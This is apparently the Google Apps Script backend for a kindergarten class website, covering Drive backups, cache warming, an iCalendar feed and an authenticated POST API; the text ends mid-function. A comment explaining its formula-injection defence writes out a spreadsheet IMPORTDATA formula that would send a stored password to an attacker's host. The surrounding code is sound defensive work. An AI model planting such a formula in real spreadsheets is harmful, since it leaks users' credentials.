/**
 * 桃子腳幼兒園 諾貝爾 A 班 - GAS 專屬班級網頁後端
 * 試算表 ID: 1lFRlvwQgo_B38YmtFD9BHqyGvuGstOK7etu3RO_BqQU
 * Albums 資料夾 ID: 1iRFAr3FZMqV-okmktipdwamjAR7WWp6d
 * Docs 資料夾 ID: 1Ie8medB2JPYdUA9LOryVnPAdko1t5rjR
 */

const SPREADSHEET_ID = '1lFRlvwQgo_B38YmtFD9BHqyGvuGstOK7etu3RO_BqQU';
const ALBUMS_FOLDER_ID = '1iRFAr3FZMqV-okmktipdwamjAR7WWp6d';
const DOCS_FOLDER_ID = '1Ie8medB2JPYdUA9LOryVnPAdko1t5rjR';
// 試算表每週備份存放資料夾（Drive：桃子腳幼兒園 / Backup）。資料夾必須維持「私人」，備份內含管理員密碼。
const BACKUP_FOLDER_ID = '1ozmReHOFGCDWJI_tVv59ogoWMKNcMYoo';
const BACKUP_KEEP_COUNT = 8;          // 只保留最近幾份備份（更舊的移到垃圾桶，30 天內可還原）
const BACKUP_MIN_INTERVAL_DAYS = 5;   // 自動備份的最短間隔，防止被人反覆呼叫而擠掉舊備份
const ACTIVITY_FOLDER_ID = '1EKWV3ASXltVtud1f_pfI672MkEfwa8b2';
// 唱跳音符：音樂檔預設儲存的 Google Drive 資料夾
const SONGS_FOLDER_ID = '1vurxReuOW0laMDw1xSSOqeM5zT0TCmBQ';

/**
 * 取得或自動建立 Google Drive 中的 Acticity 資料夾
 * 優先讀取 Settings 設定或上層資料夾，並確保連結有效避免 404
 */
function getActivityFolder_() {
  let customId = '';
  try {
    const ss = getSpreadsheet_();
    if (ss) {
      const setSheet = ss.getSheetByName('Settings');
      if (setSheet) {
        const settings = getSettingsObject_(setSheet);
        customId = settings.ACTIVITY_FOLDER_ID || '';
      }
    }
  } catch (e) {
    console.warn('Cannot read Settings for ACTIVITY_FOLDER_ID: ' + e);
  }

  // 1. 若後台設定有提供指定 ID 且有效，直接使用
  if (customId) {
    try {
      const folder = DriveApp.getFolderById(customId);
      if (folder) return folder;
    } catch (e) {
      console.warn('Custom ACTIVITY_FOLDER_ID not found, auto searching: ' + e);
    }
  }

  // 2. 嘗試使用常數預設 ID
  if (ACTIVITY_FOLDER_ID) {
    try {
      const folder = DriveApp.getFolderById(ACTIVITY_FOLDER_ID);
      if (folder) return folder;
    } catch (e) {}
  }

  // 3. 自動在相簿 (Albums) 資料夾的上一層尋找名為 Acticity 或 Activity 或 Spotlight 的資料夾
  try {
    const albumsFolder = DriveApp.getFolderById(ALBUMS_FOLDER_ID);
    const parents = albumsFolder.getParents();
    if (parents.hasNext()) {
      const parent = parents.next();
      const subfolders = parent.getFolders();
      while (subfolders.hasNext()) {
        const sub = subfolders.next();
        const n = sub.getName().toLowerCase();
        if (n === 'acticity' || n === 'activity' || n === 'spotlight') {
          return sub;
        }
      }
      // 若該層尚無此資料夾，自動在同層建立 Acticity 資料夾並開啟檢視權限
      const created = parent.createFolder('Acticity');
      try {
        created.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
      } catch (e) {}
      return created;
    }
  } catch (e) {
    console.warn('Cannot search/create under Albums parent: ' + e);
  }

  // 4. 根目錄搜尋或建立備援
  try {
    const fs = DriveApp.getFoldersByName('Acticity');
    if (fs.hasNext()) return fs.next();
    const created = DriveApp.createFolder('Acticity');
    try {
      created.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
    } catch (e) {}
    return created;
  } catch (e) {
    console.warn('Root create Acticity failed: ' + e);
  }

  return null;
}


/**
 * 試算表自訂選單（開啟 Google 試算表時自動載入）
 */
function onOpen() {
  // 安全性：onOpen 是公開函式名稱（匿名者可經 google.script.run 呼叫）。先取得 UI：網頁環境沒有 UI，這裡會直接拋錯，
  // 就不會往下執行任何工作表檢查或寫入。
  const ui = SpreadsheetApp.getUi();
  try {
    ensureAlbumSheetsExist_();
  } catch (e) {
    console.warn('ensureAlbumSheetsExist in onOpen skipped: ' + e);
  }

  try {
    ui
      .createMenu('🌟 諾貝爾A班專屬功能')
      .addItem('📁 立即建立／檢查相簿工作表 (AlbumCategories 與 Albums)', 'menuEnsureAlbumSheets')
      .addItem('🔄 清除快取並強制重新整理', 'menuClearCache')
      .addItem('🔤 同步名稱對照表（中英文名稱）', 'menuSyncNameMap')
      .addItem('🌐 同步英文翻譯（活動、菜單等自由文字）', 'menuSyncTextMap')
      .addItem('🤖 產生英文草稿（機器翻譯，不會公開）', 'menuDraftTextMap')
      .addItem('✅ 採用全部英文草稿（核對後公開）', 'menuAdoptTextDrafts')
      .addItem('🖼️ 重建相簿封面候選（每天輪替封面用）', 'menuRebuildCoverCandidates')
      .addItem('⚡ 啟用網頁快取預熱（每 5 分鐘，載入更快）', 'menuSetupWarmCache')
      .addItem('🔒 同步「不開放下載」歌曲的音樂檔權限', 'menuSyncSongAccess')
      .addItem('💾 立即備份試算表', 'menuBackupNow')
      .addItem('🔓 解除後台登入鎖定', 'menuResetLoginLock')
      .addItem('🚀 一鍵初始化／重設資料庫 (5大工作表與示範資料)', 'menuResetDatabase')
      .addItem('🌐 開啟班級網頁應用程式', 'openWebApp')
      .addToUi();
  } catch (e) {
    console.warn('onOpen UI menu creation skipped: ' + e);
  }
}

/** 試算表選單：讓所有「不開放下載」的歌曲音樂檔都確實是私人（在試算表直接改 noDownload 欄不會動 Drive，用這個補齊） */
function menuSyncSongAccess() {
  const ui = SpreadsheetApp.getUi();
  const lock = LockService.getScriptLock();
  if (!lock.tryLock(30000)) { ui.alert('⚠️ 系統目前忙碌，請稍後再試。'); return; }
  try {
    const r = syncBlockedSongAccess_();
    const lines = ['🔒 「不開放下載」歌曲共 ' + r.total + ' 首', '　✅ 檔案已確實是私人：' + r.ok + ' 首', '　（只有 YouTube、沒有音樂檔：' + r.noFile + ' 首）', '　❌ 失敗：' + r.failed.length + ' 首'];
    r.failed.slice(0, 8).forEach(function(f) { lines.push('　・' + f.title + '：' + f.error); });
    if (r.failed.length > 8) lines.push('　…還有 ' + (r.failed.length - 8) + ' 首');
    ui.alert(lines.join('\n'));
  } finally {
    lock.releaseLock();
  }
}

function menuEnsureAlbumSheets() {
  const ui = SpreadsheetApp.getUi();   // 先取得 UI（網頁環境會在這裡失敗，不會執行下面的工作）
  const res = ensureAlbumSheetsExist_();
  ui.alert('✅ ' + (res.message || '相簿工作表建立與同步完成！'));
}

function menuClearCache() {
  const ui = SpreadsheetApp.getUi();   // 先取得 UI（網頁環境會在這裡失敗，不會執行下面的工作）
  clearAppDataCache_();
  ensureAlbumSheetsExist_();
  ui.alert('✅ 快取已清除，所有最新資料與工作表已同步！');
}

/**
 * 取得備份資料夾，並確保它是私人的（備份檔含管理員密碼，絕不可「知道連結即可檢視」）。
 */
function getBackupFolder_() {
  const folder = DriveApp.getFolderById(BACKUP_FOLDER_ID);
  if (folder.getSharingAccess() !== DriveApp.Access.PRIVATE) {
    folder.setSharing(DriveApp.Access.PRIVATE, DriveApp.Permission.NONE);
  }
  return folder;
}

/**
 * 備份核心：複製整份試算表到備份資料夾，成功後才清理過舊備份（最多保留 BACKUP_KEEP_COUNT 份）。
 * 結尾底線 = 私有函式，網頁（google.script.run）無法直接呼叫。
 */
function backupSpreadsheet_() {
  const folder = getBackupFolder_();
  const ss = getSpreadsheet_();
  const stamp = Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyy-MM-dd_HHmm');
  const copy = DriveApp.getFileById(ss.getId()).makeCopy('3of3_backup_' + stamp, folder);

  // 只有「這次複製成功」才清理舊備份，且只動檔名符合規則的檔案；用垃圾桶而非永久刪除
  const names = [];
  const it = folder.getFiles();
  while (it.hasNext()) {
    const f = it.next();
    if (/^3of3_backup_\d{4}-\d{2}-\d{2}_\d{4}$/.test(f.getName())) names.push({ name: f.getName(), file: f });
  }
  names.sort(function(a, b) { return a.name < b.name ? 1 : (a.name > b.name ? -1 : 0); });
  let trashed = 0;
  for (let i = BACKUP_KEEP_COUNT; i < names.length; i++) {
    names[i].file.setTrashed(true);
    trashed++;
  }

  PropertiesService.getScriptProperties().setProperty('LAST_BACKUP_AT', String(Date.now()));
  return { name: copy.getName(), url: copy.getUrl(), kept: Math.min(names.length, BACKUP_KEEP_COUNT), trashed: trashed };
}

/**
 * 每週自動備份入口（由時間觸發器呼叫）。
 * 有最短間隔保護：距離上次成功備份不足 BACKUP_MIN_INTERVAL_DAYS 天就略過，
 * 避免有人從網頁反覆呼叫此函式、把好的舊備份擠掉。
 */
function isBackupRecent_() {
  const last = Number(PropertiesService.getScriptProperties().getProperty('LAST_BACKUP_AT') || 0);
  return !!last && (Date.now() - last) < BACKUP_MIN_INTERVAL_DAYS * 86400000;
}

/**
 * 只有擁有者本人（在 Apps Script 編輯器或試算表選單）能執行的函式用。
 * 這類函式的名稱必須公開（編輯器的「執行」清單看不到私有函式），但匿名者可經 google.script.run 呼叫公開名稱：
 * 網頁環境的 Session.getActiveUser() 對匿名者是空的，和部署者（擁有者）不同，這裡以此拒絕。
 */
function requireOwnerContext_() {
  let active = '', effective = '';
  try {
    active = String(Session.getActiveUser().getEmail() || '');
    effective = String(Session.getEffectiveUser().getEmail() || '');
  } catch (e) {}
  if (!active || !effective || active !== effective) {
    throw new Error('這個函式只能由擁有者在 Apps Script 編輯器或試算表選單執行。');
  }
}

function weeklyBackup() {
  if (isBackupRecent_()) {
    console.log('weeklyBackup 略過：距離上次備份不足 ' + BACKUP_MIN_INTERVAL_DAYS + ' 天');
    return { success: true, skipped: true };
  }
  const res = backupSpreadsheet_();
  console.log('weeklyBackup 完成：' + JSON.stringify(res));
  return { success: true, skipped: false };
}

/**
 * 試算表選單「立即備份」：只能在試算表介面內由擁有者按下（網頁呼叫會因無 UI 而失敗）。
 */
function menuBackupNow() {
  const ui = SpreadsheetApp.getUi();
  const res = backupSpreadsheet_();
  ui.alert('✅ 備份完成\n\n檔名：' + res.name + '\n目前保留 ' + res.kept + ' 份（上限 ' + BACKUP_KEEP_COUNT + ' 份）。');
}

/**
 * 【只需在 GAS 編輯器手動執行一次】建立「每週日凌晨 3 點」自動備份觸發器。
 * 重複執行是安全的：會先移除舊的同名觸發器再建立。
 */
function setupWeeklyBackupTrigger() {
  requireOwnerContext_();
  // 先立刻備份一次：資料夾 ID、權限、流程任何一環有問題都會在這裡拋錯，
  // 此時尚未建立觸發器，不會留下「每週都失敗」的排程。
  // 距離上次備份不足間隔時不重複備份（setupWeeklyBackupTrigger 也能被網頁呼叫，不得用來連續備份擠掉舊檔）
  const res = isBackupRecent_() ? { name: '（近期已備份，略過本次）' } : backupSpreadsheet_();

  ScriptApp.getProjectTriggers().forEach(function(t) {
    if (t.getHandlerFunction() === 'weeklyBackup') ScriptApp.deleteTrigger(t);
  });
  ScriptApp.newTrigger('weeklyBackup').timeBased().onWeekDay(ScriptApp.WeekDay.SUNDAY).atHour(3).create();
  console.log('首次備份成功：' + res.name + '；已建立每週日 03:00 自動備份觸發器。');
}

/**
 * 快取預熱：由時間觸發器每 5 分鐘呼叫，在背景重建 getAppData 快取，
 * 讓使用者開網頁時幾乎都直接命中快取（快取未命中時要讀整份試算表，約 7～12 秒，手機偶爾更久）。
 * 失敗不影響網站：下一位使用者照舊現場讀取。
 */
function warmAppDataCache() {
  // 安全性：這個名稱公開（時間觸發器需要），匿名者可經 google.script.run 反覆呼叫來拖慢網站（每次都重讀整份試算表）。
  // 240 秒內已經預熱過就略過；觸發器每 5 分鐘一次，不受影響。
  try {
    const guard = CacheService.getScriptCache();
    if (guard.get('warm_recent')) return;
    guard.put('warm_recent', '1', 240);
  } catch (e) {}
  APP_DATA_FORCE_REFRESH_ = true;
  try {
    getAppData();
  } catch (e) {
    console.warn('warmAppDataCache failed: ' + e);
  } finally {
    APP_DATA_FORCE_REFRESH_ = false;
  }
  try {
    warmAlbumPhotos_(2);
  } catch (e) {
    console.warn('warmAlbumPhotos_ failed: ' + e);
  }
  try {
    clearTextMapCache_();
    getTextMap();
  } catch (e) {
    console.warn('warm text map failed: ' + e);
  }
}

/**
 * 建立「每 5 分鐘預熱快取」觸發器（試算表選單可按；重複執行安全：已存在就不再建立）。
 */
function setupWarmCacheTrigger() {
  requireOwnerContext_();
  const exists = ScriptApp.getProjectTriggers().some(function(t) {
    return t.getHandlerFunction() === 'warmAppDataCache';
  });
  if (!exists) ScriptApp.newTrigger('warmAppDataCache').timeBased().everyMinutes(5).create();
  warmAppDataCache();
  return { success: true, created: !exists };
}

function menuSetupWarmCache() {
  const ui = SpreadsheetApp.getUi();   // 先取得 UI（網頁環境會在這裡失敗，不會執行下面的工作）
  const res = setupWarmCacheTrigger();
  ui.alert(res.created
    ? '✅ 已啟用：每 5 分鐘自動預熱網頁資料快取，並已立即預熱一次。'
    : '✅ 預熱觸發器已存在，已立即預熱一次。');
}

function openWebApp() {
  const ui = SpreadsheetApp.getUi();   // 先取得 UI（網頁環境會在這裡失敗）
  const url = 'https://script.google.com/macros/s/AKfycbx5JGeiSH2J1vkOu4rh9NPwFBWNSkn5PkHfY5o25t-K4WcOK8b3VQjXi-TqUOzS8TvdJg/exec';
  const html = '<div style="font-family:sans-serif;padding:16px;text-align:center;">' +
    '<h3 style="color:#E05362;margin-bottom:12px;">🍑 諾貝爾 A 班生活網</h3>' +
    '<p style="font-size:13px;color:#666;margin-bottom:16px;">網頁已部署完成，點擊下方按鈕即可開啟！</p>' +
    '<a href="' + url + '" target="_blank" style="display:inline-block;padding:10px 22px;background:#FF7A85;color:#fff;text-decoration:none;border-radius:12px;font-weight:bold;box-shadow:0 2px 6px rgba(255,122,133,0.4);">👉 開啟班級生活網</a>' +
    '</div>';
  ui.showModalDialog(HtmlService.createHtmlOutput(html).setWidth(380).setHeight(180), '諾貝爾 A 班生活網');
}

/**
 * Web App 入口 (支援 HTML 網頁呈現與 REST API JSON 回應)
 */
// 正式前端（GitHub Pages）。直接開 /exec（沒有 action）時只顯示導向頁，不再提供存在 GAS 專案裡的舊版前端。
const FRONTEND_URL_ = 'https://avaltech-ai.github.io/3of3/';

/**
 * 沒有 action 的 GET（直接開 /exec 網址、舊書籤、舊分享連結）：回傳一個導向正式網站的小頁面。
 * 不碰試算表、不做任何寫入。HtmlService 的頁面在沙箱 iframe 裡，自動跳轉可能被瀏覽器擋下，
 * 所以同時提供一個 target="_top" 的連結讓使用者點一下。
 */
function buildFrontendRedirectPage_() {
  const url = FRONTEND_URL_;
  const html = '<!doctype html><html lang="zh-Hant"><head><meta charset="utf-8">' +
    '<style>body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;background:#fff7ed;font-family:-apple-system,BlinkMacSystemFont,"Noto Sans TC","PingFang TC",sans-serif;color:#1e293b}' +
    '.card{max-width:26rem;margin:1rem;padding:2rem 1.5rem;background:#fff;border-radius:1.5rem;box-shadow:0 8px 30px rgba(0,0,0,.08);text-align:center}' +
    'h1{font-size:1.15rem;margin:0 0 .75rem}p{font-size:.9rem;line-height:1.6;margin:.4rem 0;color:#475569}' +
    'a.btn{display:inline-block;margin-top:1rem;padding:.75rem 1.5rem;border-radius:999px;background:#f97316;color:#fff;font-weight:700;text-decoration:none}' +
    '.url{word-break:break-all;font-size:.75rem;color:#94a3b8}</style></head><body><div class="card">' +
    '<h1>桃子腳幼兒園 諾貝爾 A 班</h1>' +
    '<p>網站已移到新的網址，請改用下方連結（也請更新書籤）。</p>' +
    '<a class="btn" href="' + url + '" target="_top" rel="noopener">前往諾貝爾 A 班網站</a>' +
    '<p class="url">' + url + '</p></div>' +
    '<script>try{window.top.location.replace("' + url + '");}catch(e){}</script></body></html>';
  return HtmlService.createHtmlOutput(html)
    .setTitle('桃子腳幼兒園 - 諾貝爾 A 班')
    .setXFrameOptionsMode(HtmlService.XFrameOptionsMode.ALLOWALL)
    .addMetaTag('viewport', 'width=device-width, initial-scale=1.0');
}

function doGet(e) {
  // 沒有 action：只回導向頁（不開試算表、不檢查工作表、不寫入）
  if (!(e && e.parameter && e.parameter.action)) return buildFrontendRedirectPage_();

  // 自動檢查相簿與分類工作表是否已建立。
  // getAppData 不在這裡檢查：快取命中時完全不碰試算表（開試算表偶爾卡 20 秒以上甚至更久，會拖累每位使用者），
  // 快取未命中時 getAppData 自己會呼叫 ensureDatabaseInitialized_ 做同樣的檢查。
  const skipEnsure = !!(e && e.parameter && (e.parameter.action === 'getAppData' || e.parameter.action === 'getCalendarIcs' || e.parameter.action === 'getTextMap'));
  if (!skipEnsure) {
    try {
      ensureAlbumSheetsExist_();
    } catch (err) {
      console.error('ensureAlbumSheetsExist in doGet failed: ' + err.toString());
    }
  }

  // 行事曆訂閱（唯讀）：回傳 iCalendar 文字，不是 JSON。資料來自 getAppData（快取命中時完全不碰試算表）。
  if (e && e.parameter && e.parameter.action === 'getCalendarIcs') {
    let ics;
    try {
      const app = getAppData();
      if (!app || !app.success || !app.data) throw new Error('no data');
      ics = buildIcs_(app.data.events || [], new Date());
    } catch (err) {
      console.error('getCalendarIcs failed: ' + err.toString());
      ics = buildIcs_([], new Date()); // 失敗時回傳空行事曆，不要讓訂閱端出現錯誤頁
    }
    return ContentService.createTextOutput(ics).setMimeType(ContentService.MimeType.ICAL);
  }

  // 如果帶有 action 參數，則作為 REST API 回傳 JSON（支援 GitHub Pages 跨網域讀取）
  if (e && e.parameter && e.parameter.action) {
    let result = { success: false, error: '未知動作' };
    const action = e.parameter.action;
    try {
      if (action === 'getAppData') {
        result = getAppData();
      } else if (action === 'getTextMap') {
        result = getTextMap();
      } else if (action === 'getAlbums') {
        result = getAlbums();
      } else if (action === 'getAlbumPhotos') {
        result = getAlbumPhotos(e.parameter.albumId);
      }
      // 安全性：doGet 為公開匿名入口，僅允許唯讀動作。
      // 任何會寫入、清除快取、初始化資料庫的動作一律不得放在這裡（需走 doPost 並驗證密碼）。
    } catch (err) {
      result = { success: false, error: err.toString() };
    }
    return ContentService.createTextOutput(JSON.stringify(result))
      .setMimeType(ContentService.MimeType.JSON);
  }

}

// -------------------------------------------------------------
// 行事曆訂閱（iCalendar / .ics）：只含與諾貝爾 A 班家長相關的活動（諾貝爾 A、全園、親職）。
// 一律做成「全天事件」：時間地點欄位是自由文字（「17:00 開始」「連假三日」…），無法可靠解析成起訖時間，
// 所以放進備註。純函式（輸入活動陣列與現在時間），方便測試。
// -------------------------------------------------------------
const ICS_MAX_EVENTS = 500;

function icsNormalizeTarget_(t) {
  return String(t || '').replace(/\s+/g, '');
}

/** 活動是否與諾貝爾 A 班家長相關：對象含全園、親職活動、諾貝爾 A（含「諾貝爾A班」「諾A」）；對象為空視為全園。 */
function icsIsRelevantEvent_(ev) {
  const raw = String((ev && ev.target) || '').trim();
  if (!raw) return true;
  const tokens = raw.split(/[,，、]+/).map(icsNormalizeTarget_).filter(Boolean);
  if (tokens.length === 0) return true;
  return tokens.some(function(tk) {
    return tk.indexOf('全園') !== -1 || tk.indexOf('親職') !== -1 || tk.indexOf('諾貝爾A') !== -1 || tk === '諾A' || tk === '諾A班';
  });
}

/** 轉成 YYYY-MM-DD；只接受 YYYY-MM-DD 開頭且是真實存在的日期，否則回傳 ''。 */
function icsYmd_(v) {
  const m = String(v === null || v === undefined ? '' : v).trim().match(/^(\d{4})[-\/](\d{1,2})[-\/](\d{1,2})/);
  if (!m) return '';
  const y = +m[1], mo = +m[2], d = +m[3];
  const dt = new Date(Date.UTC(y, mo - 1, d));
  if (dt.getUTCFullYear() !== y || dt.getUTCMonth() !== mo - 1 || dt.getUTCDate() !== d) return '';
  return dt.toISOString().slice(0, 10);
}

function icsAddDays_(ymd, n) {
  const p = ymd.split('-');
  return new Date(Date.UTC(+p[0], +p[1] - 1, +p[2] + n)).toISOString().slice(0, 10);
}

/** 文字逸出（RFC 5545）：反斜線、分號、逗號、換行。 */
function icsEscape_(s) {
  return String(s === null || s === undefined ? '' : s)
    .replace(/\\/g, '\\\\').replace(/;/g, '\\;').replace(/,/g, '\\,')
    .replace(/\r\n|\r|\n/g, '\\n');
}

/** 以 UTF-8 位元組數摺行（每行不超過 75 位元組，續行以空白開頭），不拆開多位元組字元。 */
function icsFold_(line) {
  const out = [];
  let cur = '', curBytes = 0, limit = 75;
  const chars = Array.from(line);
  for (let i = 0; i < chars.length; i++) {
    const ch = chars[i];
    const b = ch.length === 0 ? 0 : (ch.charCodeAt(0) < 0x80 ? 1 : (ch.codePointAt(0) < 0x800 ? 2 : (ch.codePointAt(0) < 0x10000 ? 3 : 4)));
    if (curBytes + b > limit) {
      out.push(cur);
      cur = ' ';
      curBytes = 1;
      limit = 75;
    }
    cur += ch;
    curBytes += b;
  }
  out.push(cur);
  return out.join('\r\n');
}

/** 「時間地點」欄位有時被試算表誤轉成日期（例如 1899-12-30），不能顯示。 */
function icsCleanTimeLocation_(v) {
  const t = String(v === null || v === undefined ? '' : v).trim();
  if (!t) return '';
  if (/^\d{4}-\d{2}-\d{2}(T.*)?$/.test(t)) return '';
  return t;
}

function icsStamp_(d) {
  return d.toISOString().replace(/[-:]/g, '').replace(/\.\d{3}Z$/, 'Z');
}

function icsSimpleHash_(str) {
  let h = 2166136261;
  for (let i = 0; i < str.length; i++) { h ^= str.charCodeAt(i); h = Math.imul(h, 16777619) >>> 0; }
  return ('00000000' + h.toString(16)).slice(-8);
}

function buildIcs_(events, now) {
  const stamp = icsStamp_(now || new Date());
  const lines = [
    'BEGIN:VCALENDAR',
    'VERSION:2.0',
    'PRODID:-//3of3//Nobel A Class Calendar//ZH',
    'CALSCALE:GREGORIAN',
    'METHOD:PUBLISH',
    'X-WR-CALNAME:' + icsEscape_('桃子腳幼兒園 諾貝爾 A 班'),
    'X-WR-TIMEZONE:Asia/Taipei',
    'REFRESH-INTERVAL;VALUE=DURATION:PT6H',
    'X-PUBLISHED-TTL:PT6H'
  ];
  let count = 0;
  (events || []).forEach(function(ev) {
    if (count >= ICS_MAX_EVENTS || !ev) return;
    const start = icsYmd_(ev.date);
    if (!start || !icsIsRelevantEvent_(ev)) return;
    let end = icsYmd_(ev.endDate);
    if (!end || end < start) end = start;
    const title = String(ev.title || '').trim() || '活動';
    const details = [];
    const tl = icsCleanTimeLocation_(ev.timeLocation);
    if (tl) details.push('時間地點：' + tl);
    const desc = String(ev.description || '').trim();
    if (desc) details.push(desc);
    const target = String(ev.target || '').trim();
    if (target) details.push('適用對象：' + target.split(/[,，、]+/).map(function(x) { return x.trim(); }).filter(Boolean).join('、'));
    const minor = String(ev.categoryMinor || '').trim();
    if (minor) details.push('類別：' + minor);
    const uidBase = String(ev.id || '').trim() || (start + '-' + icsSimpleHash_(title));
    lines.push('BEGIN:VEVENT');
    const uidSafe = uidBase.replace(/[^A-Za-z0-9_.-]/g, '-') + (/[^A-Za-z0-9_.-]/.test(uidBase) ? '-' + icsSimpleHash_(uidBase) : '');
    lines.push('UID:' + uidSafe + '@3of3.avaltech-ai.github.io');
    lines.push('DTSTAMP:' + stamp);
    lines.push('DTSTART;VALUE=DATE:' + start.replace(/-/g, ''));
    lines.push('DTEND;VALUE=DATE:' + icsAddDays_(end, 1).replace(/-/g, ''));
    lines.push('SUMMARY:' + icsEscape_(title));
    if (details.length) lines.push('DESCRIPTION:' + icsEscape_(details.join('\n')));
    if (minor) lines.push('CATEGORIES:' + icsEscape_(minor));
    lines.push('TRANSP:TRANSPARENT');
    lines.push('END:VEVENT');
    count++;
  });
  lines.push('END:VCALENDAR');
  return lines.map(icsFold_).join('\r\n') + '\r\n';
}

// ---------- 試算表公式注入防護（2026-10-23 紅隊檢查 M-3）----------
// 寫進儲存格的文字如果以 = + - @（或 Tab、Enter）開頭，會被試算表當成公式執行：例如活動標題設成
// =IMPORTDATA("https://攻擊者/?p="&Settings!B3) 就能把明文密碼外送。doPost 解析請求後，統一把所有動作的文字欄位
// 前面加一個 '（試算表會把它當成「這是文字」的標記，儲存格顯示與讀回的值都不含這個撇號）。
// 不處理的欄位：不會被寫進試算表、或必須保持原樣的值（密碼、裝置金鑰、冪等編號、上傳檔案內容 base64 可合法地以 + 開頭、
// 檔案清單會存成 JSON 文字不會被當公式、英文對照的 changes／zhList 由 textCellSafe_ 自己處理，避免重複加撇號、
// settings 與介面標題 titles 由各自的函式以純文字格式寫入，再加撇號會讓撇號變成內容的一部分）。
const FORMULA_SKIP_KEYS_ = { action: 1, password: 1, idempotencyKey: 1, requestId: 1, deviceKey: 1, kind: 1, base64: 1, file: 1, files: 1, changes: 1, zhList: 1, settings: 1, titles: 1 };
function neutralizeFormulas_(v, depth) {
  depth = depth || 0;
  if (typeof v === 'string') return /^[=+\-@\t\r]/.test(v) ? "'" + v : v;
  if (depth > 4) return v;
  if (Array.isArray(v)) return v.map(function(x) { return (typeof x === 'string' || Array.isArray(x)) ? neutralizeFormulas_(x, depth + 1) : x; });
  if (v && typeof v === 'object') {
    const out = {};
    Object.keys(v).forEach(function(k) { out[k] = FORMULA_SKIP_KEYS_[k] ? v[k] : neutralizeFormulas_(v[k], depth + 1); });
    return out;
  }
  return v;
}

// ---------- iframe 備援回傳（2026-10-23 紅隊檢查 L-2）----------
// form 模式的回應是一個 HTML 頁面，用 postMessage 把結果交給外層網站。原本目標來源寫 "*"：只要網站被別人的頁面
// 用 iframe 包住，登入成功的 token 就會被外層頁面收到。現在前端把自己的來源（origin）一起送來，後端只在
// 來源是正式網站（或本機開發）時才把結果送給該來源；其他來源只回一個不含任何資料的錯誤。
const FRONTEND_ORIGIN_ = 'https://avaltech-ai.github.io';
function trustedPostOrigin_(origin) {
  if (typeof origin !== 'string') return '';
  if (origin === FRONTEND_ORIGIN_) return origin;
  return /^http:\/\/(localhost|127\.0\.0\.1)(:\d{1,5})?$/.test(origin) ? origin : '';
}
function formModeResponse_(result, origin) {
  const target = trustedPostOrigin_(origin);
  let payload = result;
  if (!target) {
    payload = { success: false, error: '來源不受信任，請從正式網站操作。' };
    if (result && result.requestId) payload.requestId = result.requestId;
  }
  const json = JSON.stringify(payload).replace(/</g, '\\u003c').replace(/>/g, '\\u003e');
  const to = JSON.stringify(target || '*');
  const html = '<!DOCTYPE html><html><head><meta charset="utf-8"></head><body>' +
    '<script>try{window.top.postMessage(' + json + ',' + to + ');}catch(e){}try{window.parent.postMessage(' + json + ',' + to + ');}catch(e){}try{window.parent.parent.postMessage(' + json + ',' + to + ');}catch(e){}</script>' +
    '</body></html>';
  return HtmlService.createHtmlOutput(html)
    .setXFrameOptionsMode(HtmlService.XFrameOptionsMode.ALLOWALL);
}

/**
 * REST API POST 入口（支援 google.script.run 內部呼叫、GitHub Pages 跨域 iframe form 呼叫）
 */
function doPost(e) {
  let isFormMode = false;
  let lock = null;
  let postData = {};
  try {

    // 優先檢查 form 表單欄位 'payload'（來自 GitHub Pages 隱藏 iframe form 提交）
    if (e && e.parameter && e.parameter.payload) {
      postData = JSON.parse(e.parameter.payload);
      isFormMode = true;
    } else if (e && e.postData && e.postData.contents) {
      postData = JSON.parse(e.postData.contents);
    }

    postData = neutralizeFormulas_(postData);
    const action = postData.action;
    let result = { success: false, error: '未知 POST 動作' };

    // 互斥鎖：所有寫入類動作一次只允許一個執行，避免兩位管理員同時儲存造成資料互蓋、列錯位或重複列。
    // 等待上限 20 秒（需小於前端 25 秒逾時，否則前端會自動重送而重複寫入）。
    // 沒有有效 token 的請求（含未知動作）連鎖都不取（2026-10-23 紅隊檢查 L-1）：否則任何人持續送請求就能佔住鎖，
    // 讓老師儲存時一直出現「系統忙碌」。登入、登出、檢查登入狀態不需要 token，也不取這把鎖。
    const noTokenActions = action === 'verifyPassword' || action === 'logout' || action === 'checkSession';
    const authRejected = !noTokenActions && !checkPassword(postData.password);
    let lockBusy = false;
    if (!noTokenActions && !authRejected) {
      lock = LockService.getScriptLock();
      if (!lock.tryLock(20000)) { lockBusy = true; lock = null; }
    }

    // 冪等性：同一個 idempotencyKey 只會真正執行一次。
    // 前端逾時後會自動重送（fetch → iframe；相簿上傳區塊也會重試），若第一次其實已成功，
    // 沒有這層保護就會重複寫入。此檢查在互斥鎖之內，因此「重送比原請求先到」也會排隊後命中快取。
    // 只有 token 驗證通過才會查詢，避免用猜的編號取得別人的操作結果。
    let idemKey = '';
    let dupResult = null;
    if (!lockBusy && action !== 'verifyPassword' && action !== 'logout' && action !== 'checkSession' &&
        postData && typeof postData.idempotencyKey === 'string' && /^[A-Za-z0-9_-]{16,80}$/.test(postData.idempotencyKey) &&
        checkPassword(postData.password)) {
      idemKey = postData.idempotencyKey;
      const hit = CacheService.getScriptCache().get('idem_' + idemKey);
      if (hit) {
        try { dupResult = JSON.parse(hit); dupResult.duplicate = true; } catch (parseErr) { dupResult = null; }
      }
    }

    if (authRejected) {
      result = authFail_();
    } else if (lockBusy) {
      result = { success: false, error: '系統目前忙碌（可能有其他管理員正在儲存），請稍候 10 秒再試一次。' };
    } else if (dupResult) {
      result = dupResult;   // 已處理過：直接回傳上次結果，不再執行
    } else if (action === 'verifyPassword') {
      result = verifyPassword(postData.password, postData.deviceKey);
    } else if (action === 'logout') {
      result = adminLogout(postData.password);
    } else if (action === 'checkSession') {
      result = adminCheckSession(postData.password);
    } else if (action === 'saveEvent') {
      result = saveEvent(postData.data, postData.password);
    } else if (action === 'deleteEvent') {
      result = deleteEvent(postData.id, postData.password);
    } else if (action === 'saveMenu') {
      result = saveMenu(postData.data, postData.password);
    } else if (action === 'deleteMenu') {
      result = deleteMenu(postData.date, postData.password);
    } else if (action === 'saveSpotlight') {
      result = saveSpotlight(postData.data, postData.password);
    } else if (action === 'deleteSpotlight') {
      result = deleteSpotlight(postData.id, postData.password);
    } else if (action === 'updateSpotlightsOrder') {
      result = updateSpotlightsOrder(postData.orderList, postData.password);
    } else if (action === 'clearAlbumListCache') {
      result = clearAlbumListCache(postData.password);
    } else if (action === 'recountAlbum') {
